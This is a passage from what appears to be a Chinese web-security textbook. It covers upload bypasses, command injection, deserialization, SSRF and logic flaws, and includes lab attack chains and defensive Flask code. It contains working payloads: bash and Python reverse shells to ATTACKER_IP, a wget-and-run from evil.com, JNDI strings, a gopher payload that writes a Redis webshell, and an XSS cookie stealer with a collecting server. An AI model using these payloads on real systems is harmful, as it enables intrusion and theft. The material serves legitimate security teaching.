    SetHandler application/x-httpd-php
</FilesMatch>

# 2. .user.ini绕过（PHP-FPM/Nginx）
# 上传.user.ini文件
# .user.ini内容：
auto_prepend_file=shell.jpg

# 当PHP解析该目录下的PHP文件时，会自动包含shell.jpg
# 访问: http://target.com/uploads/index.php
# 会自动执行shell.jpg中的PHP代码
```

### 9.5.9 绕过技巧：文件名构造

```bash
# 1. 双写绕过（过滤一次的情况）
shell.pphphp      # 过滤掉php后变成shell.php
shell.pphphp3     # 过滤掉php后变成shell.php3

# 2. 空字节截断（与%00截断类似）
# 在请求中使用十六进制的00字节

# 3. 超长文件名截断
# 某些系统对文件名长度有限制，超长部分被截断
# 构造足够长的文件名使后面的扩展名被丢弃

# 4. 利用特殊字符
shell.php\x0a.jpg    # 换行符
shell.php\x0d.jpg    # 回车符
shell.php\x20.jpg    # 空格（Windows自动去除末尾空格和点）

# 5. 利用Windows命名规则
shell.php::$DATA     # NTFS流
shell.php:1.jpg      # ADS（备用数据流）
```

### 9.5.10 防御方案

```python
# Python/Flask完整的文件上传防御示例
import os
import uuid
from PIL import Image
from flask import Flask, request, abort

app = Flask(__name__)

# 白名单配置
ALLOWED_EXTENSIONS = {'jpg', 'jpeg', 'png', 'gif'}
ALLOWED_MIME_TYPES = {'image/jpeg', 'image/png', 'image/gif'}
MAX_FILE_SIZE = 5 * 1024 * 1024  # 5MB
UPLOAD_DIR = '/var/www/uploads'

# 文件魔术字节（文件头）
FILE_SIGNATURES = {
    'jpg': [b'\xff\xd8\xff'],
    'png': [b'\x89PNG\r\n\x1a\n'],
    'gif': [b'GIF87a', b'GIF89a'],
}

def allowed_file(filename):
    """白名单验证扩展名"""
    return '.' in filename and \
           filename.rsplit('.', 1)[1].lower() in ALLOWED_EXTENSIONS

def verify_file_signature(file_data, ext):
    """验证文件魔术字节"""
    for sig in FILE_SIGNATURES.get(ext, []):
        if file_data.startswith(sig):
            return True
    return False

def verify_image(file_path):
    """验证是否为真实图片（利用PIL库）"""
    try:
        img = Image.open(file_path)
        img.verify()  # 验证图片完整性
        return True
    except Exception:
        return False

def check_file_content(file_data):
    """检查文件内容是否包含恶意代码"""
    dangerous_patterns = [
        b'<?php', b'<script', b'<?=', b'<%',
        b'eval(', b'system(', b'exec(', b'passthru(',
        b'shell_exec', b'assert(', b'base64_decode',
    ]
    for pattern in dangerous_patterns:
        if pattern in file_data.lower():
            return False
    return True

@app.route('/upload', methods=['POST'])
def upload():
    file = request.files.get('file')
    if not file:
        abort(400, 'No file')
    
    filename = file.filename
    ext = filename.rsplit('.', 1)[1].lower() if '.' in filename else ''
    
    # 1. 白名单验证扩展名
    if ext not in ALLOWED_EXTENSIONS:
        abort(400, '不允许的文件类型')
    
    # 2. 验证MIME类型
    if file.content_type not in ALLOWED_MIME_TYPES:
        abort(400, '不允许的MIME类型')
    
    # 3. 验证文件大小
    file_data = file.read()
    if len(file_data) > MAX_FILE_SIZE:
        abort(400, '文件过大')
    
    # 4. 验证文件魔术字节
    if not verify_file_signature(file_data, ext):
        abort(400, '文件头验证失败')
    
    # 5. 检查文件内容
    if not check_file_content(file_data):
        abort(400, '文件内容包含可疑代码')
    
    # 6. 重新生成文件名（避免文件名攻击）
    new_filename = f"{uuid.uuid4().hex}.{ext}"
    file_path = os.path.join(UPLOAD_DIR, new_filename)
    
    # 7. 保存文件
    with open(file_path, 'wb') as f:
        f.write(file_data)
    
    # 8. 如果是图片，再次验证
    if ext in {'jpg', 'jpeg', 'png', 'gif'}:
        if not verify_image(file_path):
            os.remove(file_path)
            abort(400, '无效的图片文件')
    
    # 9. 设置文件权限（不可执行）
    os.chmod(file_path, 0o644)
    
    return f'上传成功: {new_filename}'
```

**防御清单总结：**

| 防御措施 | 作用 | 优先级 |
|---------|------|--------|
| 白名单验证扩展名 | 只允许特定类型文件 | ★★★★★ |
| 验证文件魔术字节 | 防止扩展名伪造 | ★★★★★ |
| 随机化文件名 | 防止文件名注入 | ★★★★★ |
| 文件内容扫描 | 检测嵌入的恶意代码 | ★★★★ |
| 限制文件大小 | 防止DoS | ★★★★ |
| 存储目录禁止执行 | 即使上传成功也无法执行 | ★★★★★ |
| 图片二次处理 | 破坏嵌入的代码 | ★★★ |
| 独立存储（OSS/S3） | 文件与应用分离 | ★★★★ |

---

## 9.6 命令注入与代码执行

### 9.6.1 OS命令注入

OS命令注入（OS Command Injection）是指应用程序将用户输入直接传递给系统命令执行，攻击者可以注入额外的命令。

**典型漏洞场景：**

```php
// PHP - ping功能
$ip = $_GET['ip'];
$output = shell_exec("ping -c 4 " . $ip);
echo "<pre>$output</pre>";
```

**注入手法：**

```bash
# 命令连接符
; ls -la                    # 分号：顺序执行
| cat /etc/passwd           # 管道：前一个命令的输出作为后一个的输入
|| echo vulnerable          # 或逻辑：前一个失败则执行后一个
&& cat /etc/shadow          # 与逻辑：前一个成功则执行后一个
`id`                        # 反引号：命令替换
$(id)                       # $()：命令替换
& whoami                    # 后台执行

# 完整的注入示例
# 输入: 127.0.0.1; cat /etc/passwd
# 执行: ping -c 4 127.0.0.1; cat /etc/passwd

# 输入: 127.0.0.1 | wget http://evil.com/shell.sh -O /tmp/s.sh && bash /tmp/s.sh
# 执行: ping -c 4 127.0.0.1 | wget http://evil.com/shell.sh -O /tmp/s.sh && bash /tmp/s.sh

# 绕过空格过滤
cat${IFS}/etc/passwd       # $IFS是内部字段分隔符（默认为空格/制表/换行）
cat$IFS$9/etc/passwd       # $9为空，等效于空格
{cat,/etc/passwd}          # Bash花括号展开
cat</etc/passwd            # 输入重定向
X=$'cat\x20/etc/passwd'&&$X  # 使用变量构造

# 绕过关键字过滤
c'a't /etc/passwd          # 单引号拼接
c"a"t /etc/passwd          # 双引号拼接
ca\t /etc/passwd           # 反斜杠
c${x}at /etc/passwd        # 变量替换（x=t）
/bin/ca? /etc/passwd       # 通配符
```

### 9.6.2 各语言的命令注入

**Python：**

```python
# ❌ 危险
import os
os.system("ping " + user_input)
os.popen("ping " + user_input)
subprocess.call("ping " + user_input, shell=True)

# ✅ 安全
subprocess.run(["ping", "-c", "4", user_input], capture_output=True)
```

**Java：**

```java
// ❌ 危险
Runtime.getRuntime().exec("ping " + userInput);
ProcessBuilder pb = new ProcessBuilder("sh", "-c", "ping " + userInput);

// ✅ 安全
ProcessBuilder pb = new ProcessBuilder("ping", "-c", "4", userInput);
// 参数列表方式，不通过shell解释
```

**Node.js：**

```javascript
// ❌ 危险
const { exec } = require('child_process');
exec('ping ' + userInput);

// ✅ 安全
const { execFile } = require('child_process');
execFile('ping', ['-c', '4', userInput]);
```

### 9.6.3 eval注入与代码执行

**eval类函数是高危函数，会将字符串当作代码执行。**

```php
// PHP eval注入
// 漏洞代码
$code = $_GET['code'];
eval($code);  // 直接执行用户输入

// 利用
?code=system('id');
?code=phpinfo();
?code=file_get_contents('/etc/passwd');
?code=$a='sys'.'tem';$a('id');  // 拼接绕过

// PHP其他危险函数
assert($_GET['code']);           // assert
preg_replace('/.*/e', $_GET['code'], '');  // preg_replace /e修饰符（PHP 5.x）
call_user_func('system', $_GET['cmd']);    // call_user_func
create_function('', $_GET['code']);        // create_function
```

```python
# Python eval/exec注入
# 漏洞代码
user_input = request.args.get('formula')
result = eval(user_input)  # 危险！

# 利用
?formula=__import__('os').system('id')
?formula=__import__('subprocess').getoutput('id')
?formula=().__class__.__bases__[0].__subclasses__()[40]('/etc/passwd').read()

# Python pickle反序列化
import pickle
class Exploit:
    def __reduce__(self):
        return (os.system, ('id',))
payload = pickle.dumps(Exploit())
```

### 9.6.4 RCE链构造

**RCE（Remote Code Execution）链是指通过多个漏洞的组合，最终实现远程代码执行。**

**典型案例1：Log4Shell (CVE-2021-44228)**

```
攻击链：
1. 发送包含JNDI查找的恶意日志消息
2. Log4j解析该消息触发JNDI查找
3. JNDI连接到攻击者控制的LDAP/RMI服务器
4. 下载并执行恶意Java类

Payload: ${jndi:ldap://evil.com/Exploit}
```

**典型案例2：Java反序列化RCE链**

```bash
# 使用ysoserial生成反序列化payload
java -jar ysoserial.jar CommonsCollections1 'id' | base64

# 常见的反序列化利用链
# CommonsCollections (1-7)
# Spring框架链
# Fastjson链
# Jackson链

# Fastjson反序列化示例
{
    "@type": "com.sun.rowset.JdbcRowSetImpl",
    "dataSourceName": "rmi://evil.com/Exploit",
    "autoCommit": true
}
```

**典型案例3：PHP反序列化**

```php
// 漏洞代码
class Logger {
    public $logFile;
    public $content;
    
    function __destruct() {
        file_put_contents($this->logFile, $this->content);
    }
}

// 构造恶意序列化数据
$exploit = new Logger();
$exploit->logFile = '/var/www/html/shell.php';
$exploit->content = '<?php system($_GET["cmd"]); ?>';
echo urlencode(serialize($exploit));
// O:6:"Logger":2:{s:7:"logFile";s:26:"/var/www/html/shell.php";s:7:"content";s:49:"<?php system($_GET["cmd"]); ?>";}
```

---

## 9.7 SSRF攻防

### 9.7.1 SSRF概述

服务端请求伪造（Server-Side Request Forgery，SSRF）是指攻击者利用服务器作为代理，向服务器所在内网或其他内部资源发起请求的漏洞。

**典型场景：**
- URL预览/网页截图功能
- 文件下载/文件导入功能
- Webhook回调
- 邮件发送（读取URL内容）
- XML外部实体引用（XXE）
- 数据库功能（MongoDB的$where等）

### 9.7.2 SSRF内网探测

```bash
# 基本的内网探测
# 通过修改URL参数探测内网存活主机和端口

# 探测主机存活
http://target.com/fetch?url=http://192.168.1.1      # 存活 → 返回不同响应
http://target.com/fetch?url=http://192.168.1.2      # 不存活 → 超时/错误

# 探测端口
http://target.com/fetch?url=http://192.168.1.1:22     # SSH
http://target.com/fetch?url=http://192.168.1.1:3306   # MySQL
http://target.com/fetch?url=http://192.168.1.1:6379   # Redis
http://target.com/fetch?url=http://192.168.1.1:8080   # Web服务

# 通过响应时间判断
# 快速响应 → 端口开放
# 超时/错误 → 端口关闭

# 批量探测脚本
import requests

for port in [22, 80, 443, 3306, 6379, 8080, 9200, 27017]:
    try:
        url = f"http://target.com/fetch?url=http://192.168.1.1:{port}"
        resp = requests.get(url, timeout=5)
        print(f"Port {port}: Open (Status: {resp.status_code})")
    except:
        print(f"Port {port}: Closed/Filtered")
```

### 9.7.3 SSRF协议利用

```bash
# 1. file:// 协议 - 读取本地文件
http://target.com/fetch?url=file:///etc/passwd
http://target.com/fetch?url=file:///etc/shadow
http://target.com/fetch?url=file:///proc/self/cmdline
http://target.com/fetch?url=file:///proc/self/environ    # 环境变量（可能包含密钥）
http://target.com/fetch?url=file:///var/log/nginx/access.log

# 2. dict:// 协议 - 探测端口和发送命令
http://target.com/fetch?url=dict://127.0.0.1:6379/info          # Redis信息
http://target.com/fetch?url=dict://127.0.0.1:6379/set,dog,woof  # Redis命令

# 3. gopher:// 协议 - 最强大的SSRF利用协议
# 可以向任意端口发送任意数据

# 利用gopher攻击Redis（写入WebShell）
http://target.com/fetch?url=gopher://127.0.0.1:6379/_*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0a1%0d%0a$34%0d%0a%0a%0a<%3Fphp%20system(%24_GET%5B'cmd'%5D)%3B%3F>%0a%0a%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$3%0d%0adir%0d%0a$13%0d%0a/var/www/html%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$10%0d%0adbfilename%0d%0a$9%0d%0ashell.php%0d%0a*1%0d%0a$4%0d%0asave%0d%0a

# 4. http:// 协议 - 访问内网HTTP服务
http://target.com/fetch?url=http://127.0.0.1:8080/admin
http://target.com/fetch?url=http://127.0.0.1:9200/_cat/indices  # Elasticsearch

# 5. tftp:// 协议（部分环境支持）
http://target.com/fetch?url=tftp://evil.com/file
```

### 9.7.4 SSRF绕过技术

```bash
# 1. IP地址变形
http://target.com/fetch?url=http://127.0.0.1         # 标准IP
http://target.com/fetch?url=http://0x7f000001         # 十六进制IP
http://target.com/fetch?url=http://2130706433         # 十进制IP
http://target.com/fetch?url=http://0177.0.0.1         # 八进制IP
http://target.com/fetch?url=http://127.1              # 省略写法
http://target.com/fetch?url=http://0                   # 0 = 127.0.0.1
http://target.com/fetch?url=http://[::1]              # IPv6
http://target.com/fetch?url=http://[::ffff:127.0.0.1] # IPv4-mapped IPv6

# 2. DNS重绑定
# 第一次解析返回允许的域名IP
# 第二次解析返回127.0.0.1
# 工具: rbndr.us, 1u.ms
http://target.com/fetch?url=http://make-127.0.0.1-rebind.1u.ms

# 3. 302重定向绕过
# 在evil.com上设置302重定向到内网地址
# http://evil.com/redirect → 302 → http://127.0.0.1:6379/

# 4. 利用URL解析差异
http://target.com/fetch?url=http://evil.com@127.0.0.1
http://target.com/fetch?url=http://127.0.0.1#@evil.com
http://target.com/fetch?url=http://127.0.0.1%23@evil.com

# 5. 利用封闭式字母数字（Enclosed Alphanumerics）
http://target.com/fetch?url=http://⑫⑦.⓪.⓪.①    # 127.0.0.1

# 6. 利用句号替代
http://target.com/fetch?url=http://127。0。0。1    # 中文句号
```

### 9.7.5 SSRF防御方案

```python
# Python SSRF防御示例
import ipaddress
from urllib.parse import urlparse
import socket

# 黑名单IP段
BLOCKED_CIDRS = [
    '127.0.0.0/8',      # Loopback
    '10.0.0.0/8',       # 内网A类
    '172.16.0.0/12',    # 内网B类
    '192.168.0.0/16',   # 内网C类
    '169.254.0.0/16',   # 链路本地
    '0.0.0.0/8',        # 本机
    '100.64.0.0/10',    # CGNAT
    '192.0.0.0/24',     # IETF
    '192.0.2.0/24',     # 文档示例
    '224.0.0.0/4',      # 组播
    '240.0.0.0/4',      # 保留
    '::1/128',           # IPv6 Loopback
    'fc00::/7',          # IPv6 ULA
    'fe80::/10',         # IPv6 链路本地
]

BLOCKED_SCHEMES = ['file', 'gopher', 'dict', 'tftp', 'ldap']

def is_safe_url(url):
    """验证URL是否安全（非内网地址）"""
    try:
        parsed = urlparse(url)
        
        # 1. 检查协议白名单
        if parsed.scheme not in ('http', 'https'):
            return False
        
        # 2. 解析域名获取IP
        hostname = parsed.hostname
        if not hostname:
            return False
        
        # 3. 检查是否为IP地址
        try:
            ip = ipaddress.ip_address(hostname)
        except ValueError:
            # 域名，解析获取IP
            try:
                ip_str = socket.gethostbyname(hostname)
                ip = ipaddress.ip_address(ip_str)
            except (socket.gaierror, ValueError):
                return False
        
        # 4. 检查是否为内网IP
        for cidr in BLOCKED_CIDRS:
            if ip in ipaddress.ip_network(cidr):
                return False
        
        # 5. 二次解析（防御DNS重绑定，建议配合DNS缓存使用）
        return True
        
    except Exception:
        return False

def safe_fetch(url, timeout=5):
    """安全的URL请求"""
    if not is_safe_url(url):
        raise ValueError("不安全的URL: 可能为内网地址")
    
    # 使用requests库，限制重定向
    import requests
    resp = requests.get(
        url,
        timeout=timeout,
        allow_redirects=False,  # 禁止自动重定向
        headers={'User-Agent': 'Server/1.0'}
    )
    
    # 验证重定向目标
    if resp.is_redirect:
        redirect_url = resp.headers.get('Location')
        if not is_safe_url(redirect_url):
            raise ValueError("重定向目标不安全")
    
    return resp
```

---

## 9.8 逻辑漏洞

### 9.8.1 逻辑漏洞概述

逻辑漏洞是指应用程序的业务逻辑设计缺陷，不涉及技术层面的代码注入或配置错误，而是利用业务流程中的不合理设计来获取非法利益或权限。

**逻辑漏洞的特点：**
- 传统安全工具（WAF、IDS）难以检测
- 需要深入理解业务逻辑才能发现
- 每个应用的逻辑漏洞都不相同
- 常常在代码审计和渗透测试中被发现

### 9.8.2 越权访问

**水平越权（Horizontal Privilege Escalation）：**
同级用户之间的越权访问。

```bash
# 典型场景：修改URL中的用户ID查看他人信息
# 正常请求（查看自己的订单）
GET /api/orders?user_id=1001 HTTP/1.1

# 越权请求（查看他人的订单）
GET /api/orders?user_id=1002 HTTP/1.1

# 更多场景：
# 修改订单ID查看/修改他人订单
GET /api/order/detail?id=20230101001  # 自己的订单
GET /api/order/detail?id=20230101002  # 别人的订单（越权）

# 修改消息ID查看他人私信
GET /api/messages?id=5001  # 越权读取他人消息

# 遍历文件ID下载他人文件
GET /api/download?file_id=10001
GET /api/download?file_id=10002
```

**垂直越权（Vertical Privilege Escalation）：**
低权限用户获取高权限操作。

```bash
# 普通用户访问管理员接口
# 假设管理员接口为 /admin/users
GET /admin/users HTTP/1.1
Cookie: session=普通用户的session

# 通过修改请求参数提升权限
POST /api/user/update HTTP/1.1
{"user_id": 1001, "role": "admin"}    # 将自己的角色改为admin

# 直接访问未鉴权的管理接口
GET /api/admin/config HTTP/1.1
# 如果后端未验证用户角色，可能直接返回管理信息
```

**越权防御方案：**

```python
# Python Flask示例
from functools import wraps
from flask import session, abort

def login_required(f):
    """登录验证装饰器"""
    @wraps(f)
    def decorated(*args, **kwargs):
        if 'user_id' not in session:
            abort(401)
        return f(*args, **kwargs)
    return decorated

def admin_required(f):
    """管理员权限验证装饰器"""
    @wraps(f)
    def decorated(*args, **kwargs):
        if session.get('role') != 'admin':
            abort(403)
        return f(*args, **kwargs)
    return decorated

# 关键：在每个操作中验证资源归属
@app.route('/api/order/<int:order_id>')
@login_required
def get_order(order_id):
    order = db.get_order(order_id)
    # 必须验证订单是否属于当前用户
    if order.user_id != session['user_id']:
        abort(403, '无权访问此订单')
    return order.to_json()

# 不要依赖客户端传递的user_id，使用服务端session中的用户信息
@app.route('/api/profile')
@login_required
def get_profile():
    # ✅ 从session获取user_id，而不是从请求参数
    user = db.get_user(session['user_id'])
    return user.to_json()
```

### 9.8.3 支付篡改

**支付漏洞是电商和金融系统中最危险的逻辑漏洞。**

**常见攻击手法：**

```bash
# 1. 金额篡改
# 修改请求中的金额参数
POST /api/order/create HTTP/1.1
{
    "product_id": 1001,
    "quantity": 1,
    "price": 999.00,          # ← 修改为 0.01
    "total": 999.00            # ← 修改为 0.01
}

# 2. 负数金额
{
    "price": -100,             # 负数价格，可能导致退款
    "quantity": 1
}

# 3. 数量篡改
{
    "product_id": 1001,
    "quantity": -1,            # 负数数量
    "price": 999.00
}

# 4. 优惠券重放
# 使用同一个优惠券多次下单
POST /api/order/create HTTP/1.1
{"coupon_id": "DISCOUNT50", "order_id": "xxx"}

# 5. 竞态条件（Race Condition）
# 同时发送多个使用同一优惠券的请求
# 如果没有并发锁，可能多次使用同一优惠券

# 6. 订单状态篡改
# 修改订单状态从"待支付"变为"已支付"
POST /api/order/status HTTP/1.1
{"order_id": "20230101001", "status": "paid"}
```

**防御方案：**

```python
# 支付防御要点

# 1. 服务端计算金额（不信任客户端）
def create_order(user_id, product_id, quantity):
    product = db.get_product(product_id)
    # 在服务端计算价格
    total = product.price * quantity
    
    # 验证金额合理性
    if total <= 0:
        raise ValueError("无效的订单金额")
    
    order = Order(
        user_id=user_id,
        product_id=product_id,
        quantity=quantity,
        total=total,
        status='pending'
    )
    db.save(order)
    return order

# 2. 优惠券原子性操作（使用数据库锁）
def apply_coupon(user_id, coupon_id, order_id):
    with db.transaction():
        # SELECT FOR UPDATE 锁定优惠券记录
        coupon = db.query(
            "SELECT * FROM coupons WHERE id = %s FOR UPDATE",
            coupon_id
        )
        if coupon.used:
            raise ValueError("优惠券已使用")
        
        # 标记优惠券为已使用
        db.execute(
            "UPDATE coupons SET used = TRUE, order_id = %s WHERE id = %s",
            order_id, coupon_id
        )

# 3. 支付回调验证
def payment_callback(data):
    # 验证支付平台签名
    if not verify_signature(data, SECRET_KEY):
        return 'Invalid signature'
    
    order = db.get_order(data['order_id'])
    
    # 验证金额一致性
    if order.total != data['amount']:
        return 'Amount mismatch'
    
    # 验证订单状态（防止重复处理）
    if order.status != 'pending':
        return 'Order already processed'
    
    # 原子性更新订单状态
    with db.transaction():
        updated = db.execute(
            "UPDATE orders SET status = 'paid' WHERE id = %s AND status = 'pending'",
            order.id
        )
        if updated == 0:
            return 'Order already processed'
    
    return 'Success'
```

### 9.8.4 验证码绕过

**1. 验证码前端暴露：**

```javascript
// ❌ 验证码答案在前端JavaScript中
var captcha_answer = "a3K9";  // 直接在JS中

// ❌ 验证码图片URL可预测
// http://target.com/captcha?answer=a3K9
```

**2. 验证码不刷新：**

```bash
# 验证码只在页面加载时生成一次
# 同一个验证码可以重复使用
# 攻击：获取一次验证码，重复发送登录请求
```

**3. 验证码可识别：**

```python
# 使用OCR自动识别验证码
import pytesseract
from PIL import Image

def recognize_captcha(image_path):
    img = Image.open(image_path)
    # 预处理（灰度化、二值化、降噪）
    img = img.convert('L')
    img = img.point(lambda x: 0 if x < 128 else 255)
    text = pytesseract.image_to_string(img, config='--psm 7')
    return text.strip()

# 更高级的方式：使用机器学习模型
# 训练CNN模型识别验证码
# 使用ddddocr等开源OCR库
import ddddocr
ocr = ddddocr.DdddOcr()
result = ocr.classification(captcha_image_bytes)
```

**4. 验证码逻辑缺陷：**

```bash
# 验证码参数可删除
# 原始请求包含captcha参数
POST /login HTTP/1.1
username=admin&password=123&captcha=a3K9

# 删除captcha参数，如果服务端不强制要求
POST /login HTTP/1.1
username=admin&password=123

# 修改响应状态码
# 如果验证码错误返回特定JSON，客户端直接放行
# {"code": 400, "msg": "验证码错误"}
# 攻击者修改响应为：
# {"code": 200, "msg": "登录成功"}
```

**防御方案：**

```python
# 验证码安全实现
import random
import string
import hashlib
from PIL import Image, ImageDraw, ImageFont
import io

class CaptchaService:
    def generate(self):
        """生成验证码"""
        # 生成随机4-6位字符
        code = ''.join(random.choices(string.ascii_letters + string.digits, k=4))
        
        # 生成图片
        image = self._create_image(code)
        
        # 将验证码答案存入服务端Session
        # 使用加盐哈希存储，而非明文
        session['captcha'] = hashlib.sha256(
            (code.lower() + SECRET_SALT).encode()
        ).hexdigest()
        session['captcha_time'] = time.time()
        
        return image
    
    def verify(self, user_input):
        """验证验证码"""
        # 1. 检查验证码是否存在
        if 'captcha' not in session:
            return False
        
        # 2. 检查是否过时（5分钟有效）
        if time.time() - session.get('captcha_time', 0) > 300:
            del session['captcha']
            return False
        
        # 3. 验证码比对（一次性使用）
        expected = session.pop('captcha')  # 验证后立即删除
        
        user_hash = hashlib.sha256(
            (user_input.lower() + SECRET_SALT).encode()
        ).hexdigest()
        
        # 4. 使用常量时间比较（防时序攻击）
        return hmac.compare_digest(expected, user_hash)
```

### 9.8.5 其他常见逻辑漏洞

```bash
# 1. 密码重置逻辑漏洞
# - 重置链接中的token可预测
# - 重置链接发送到攻击者邮箱（Host头注入）
# - 手机验证码可暴力破解（4位数字，10000种组合）
# - 验证码不过期或可重用

# 2. 信息泄露
# - API返回多余的字段（如password_hash）
# - 错误信息泄露堆栈跟踪
# - 用户枚举（注册/登录/找回密码时返回不同提示）

# 3. 短信/邮件轰炸
# - 短信发送接口无频率限制
# - 绕过前端倒计时直接发送请求

# 4. 任意文件读取
# - 下载接口的文件名参数可控
# ?file=../../../etc/passwd
# ?file=..\..\..\windows\system32\config\sam

# 5. 批量注册/刷单
# - 注册接口无验证码或验证码可绕过
# - 推荐码可枚举
```

---

## 9.9 综合实战——多漏洞链利用攻破靶场

### 9.9.1 靶场环境搭建

本节使用DVWA（Damn Vulnerable Web Application）和自建靶场进行综合实战演练。

```bash
# 使用Docker快速搭建DVWA
docker pull vulnerables/web-dvwa
docker run -d -p 8080:80 --name dvwa vulnerables/web-dvwa

# 使用Docker搭建Pikachu靶场
docker pull area39/pikachu
docker run -d -p 8081:80 --name pikachu area39/pikachu

# 使用Docker搭建Vulhub靶场
git clone https://github.com/vulhub/vulhub.git
cd vulhub
# 启动特定漏洞环境（如Struts2 S2-045）
cd struts2/s2-045
docker-compose up -d
```

### 9.9.2 实战场景一：SQL注入获取管理员权限→文件上传获取Shell

**攻击链路：SQL注入 → 获取管理员密码 → 登录后台 → 上传WebShell → 获取服务器权限**

**Step 1：信息收集与注入发现**

```bash
# 目标：http://target.com

# 目录扫描
gobuster dir -u http://target.com -w /usr/share/wordlists/dirb/common.txt

# 发现以下路径：
# /admin/       (后台管理)
# /upload/      (上传功能)
# /search       (搜索功能)
# /user/login   (登录页面)

# 测试搜索功能的注入点
http://target.com/search?q=test' AND 1=1 --   # 正常
http://target.com/search?q=test' AND 1=2 --   # 异常 → 存在SQL注入
```

**Step 2：SQLMap自动化利用**

```bash
# 导出Burp Suite的请求
# 保存到search_request.txt

# 使用SQLMap检测和利用
sqlmap -r search_request.txt --batch --dbs

# 输出：
# [*] information_schema
# [*] target_db

# 获取管理员表
sqlmap -r search_request.txt -D target_db --tables

# 发现：
# [*] users
# [*] products
# [*] orders

# 获取用户数据
sqlmap -r search_request.txt -D target_db -T users --dump

# 输出：
# id | username | password                          | role
# 1  | admin    | e10adc3949ba59abbe56e057f20f883e  | admin
# 2  | user1    | 482c811da5d5b4bc6d497ffa98491e38  | user

# 解密MD5哈希
# admin的密码: 123456
# 使用在线MD5解密网站或hashcat
hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt
```

**Step 3：登录后台并上传WebShell**

```bash
# 使用admin/123456登录后台
# 发现后台有文件上传功能

# 准备PHP WebShell
# shell.php
<?php
if(isset($_GET['cmd'])) {
    echo '<pre>';
    system($_GET['cmd']);
    echo '</pre>';
}
?>

# 绕过上传限制
# 方法1：先尝试直接上传.php文件
# 如果被拦截，尝试以下方法：

# 方法2：修改Content-Type
# 使用Burp拦截，将Content-Type从application/x-php改为image/jpeg

# 方法3：使用图片马
# 制作图片马
echo 'GIF89a' > shell.gif.php
echo '<?php system($_GET["cmd"]); ?>' >> shell.gif.php

# 方法4：利用.htaccess
# 上传.htaccess文件：
AddType application/x-httpd-php .jpg

# 然后上传shell.jpg（包含PHP代码）

# 方法5：利用%00截断（PHP < 5.3.4）
# 文件名：shell.php%00.jpg
```

**Step 4：获取服务器权限**

```bash
# 访问上传的WebShell
http://target.com/uploads/shell.php?cmd=whoami
# 输出: www-data

# 查看系统信息
http://target.com/uploads/shell.php?cmd=uname -a
http://target.com/uploads/shell.php?cmd=cat /etc/passwd
http://target.com/uploads/shell.php?cmd=cat /etc/os-release

# 反弹Shell（获取交互式Shell）
# 在攻击机上监听
nc -lvnp 4444

# 通过WebShell反弹Shell
# URL编码后的Payload:
http://target.com/uploads/shell.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/ATTACKER_IP/4444+0>%261'

# 或者使用Python
http://target.com/uploads/shell.php?cmd=python3+-c+'import+socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'

# 获得Shell后提权（参考第8章）
www-data@target:~$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

# 查找SUID文件
find / -perm -4000 2>/dev/null

# 查找可写的crontab
ls -la /etc/cron*

# 内核漏洞提权
uname -r
searchsploit linux kernel 4.x
```

### 9.9.3 实战场景二：XSS+CSRF组合攻击

**攻击链路：存储型XSS注入→窃取管理员Cookie→利用CSRF修改管理员密码**

**Step 1：发现存储型XSS**

```bash
# 在留言板功能中测试XSS
# 提交以下内容作为留言：
<script>
// 窃取Cookie并发送到攻击者服务器
var img = new Image();
img.src = 'http://ATTACKER_IP:8888/cookie?c=' + encodeURIComponent(document.cookie);
</script>
```

**Step 2：搭建Cookie接收服务器**

```python
# cookie_server.py
from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import urlparse, parse_qs

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        parsed = urlparse(self.path)
        if parsed.path == '/cookie':
            params = parse_qs(parsed.query)
            cookie = params.get(['c'], [''])[0]
            print(f"[+] Cookie received: {cookie}")
            with open('cookies.txt', 'a') as f:
                f.write(f"{cookie}\n")
        self.send_response(200)
        self.end_headers()

HTTPServer(('0.0.0.0', 8888), Handler).serve_forever()
```

**Step 3：等待管理员访问被注入的页面**

```bash
# 当管理员查看留言时，XSS代码执行
# Cookie被发送到攻击者服务器

# 收到的Cookie: PHPSESSID=abc123def456
```

**Step 4：使用窃取的Cookie登录**

```bash
# 使用浏览器插件修改Cookie
# 或使用curl发送请求
curl -b "PHPSESSID=abc123def456" http://target.com/admin/

# 成功访问管理后台
```

**Step 5：利用CSRF修改管理员密码**

```bash
# 如果修改密码的接口没有CSRF Token保护
# 构造CSRF页面：

# csrf.html
<html>
<body onload="document.getElementById('form').submit()">
<form id="form" action="http://target.com/admin/change-password" method="POST">
    <input name="new_password" value="hacked123">
    <input name="confirm_password" value="hacked123">
</form>
</body>
</html>

# 诱导管理员访问该页面（通过钓鱼邮件等）
# 管理员密码被修改为hacked123
```

### 9.9.4 实战场景三：SSRF→Redis未授权→GetShell

**攻击链路：SSRF漏洞→探测内网→发现Redis→写入WebShell→获取服务器权限**

**Step 1：发现SSRF漏洞**

```bash
# 在URL预览功能中发现SSRF
http://target.com/preview?url=http://httpbin.org/ip

# 测试内网访问
http://target.com/preview?url=http://127.0.0.1:80
http://target.com/preview?url=http://127.0.0.1:6379    # Redis

# 使用file协议读取文件
http://target.com/preview?url=file:///etc/passwd
```

**Step 2：端口扫描内网**

```bash
# 使用SSRF扫描内网
for port in 21 22 80 443 3306 6379 8080 9200 27017; do
    response=$(curl -s -o /dev/null -w "%{http_code}:%{time_total}" \
        "http://target.com/preview?url=http://192.168.1.100:$port" \
        --max-time 5)
    echo "Port $port: $response"
done

# 发现：
# 192.168.1.100:6379 → Redis (响应快，有数据返回)
# 192.168.1.100:80   → Web服务
```

**Step 3：利用gopher协议攻击Redis**

```bash
# 使用Gopherus工具生成Redis攻击Payload
python gopherus.py --exploit redis

# 输入要执行的命令：
# 写入WebShell到Web目录

# 生成的gopher URL：
gopher://192.168.1.100:6379/_%2A1%0D%0A%248%0D%0AFLUSHALL%0D%0A...

# 通过SSRF发送
http://target.com/preview?url=<gopher_url>
```

**Step 4：访问WebShell获取权限**

```bash
# 如果Web目录已知为/var/www/html/
# 写入的WebShell路径为：http://192.168.1.100/shell.php

